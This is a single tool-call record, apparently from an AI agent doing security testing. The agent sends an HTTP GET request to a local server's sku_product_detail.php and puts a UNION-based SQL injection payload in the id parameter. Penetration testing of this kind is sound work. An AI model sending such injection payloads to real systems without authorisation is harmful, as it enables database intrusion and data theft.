# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test sku_product_detail.php id parameter for UNION-based SQL injection","directly_call_identifier":"test_sku_product_detail_sqli_union","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"id=1%27%20UNION%20SELECT%201%2C2%2C3%2C4%2C5--%20","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

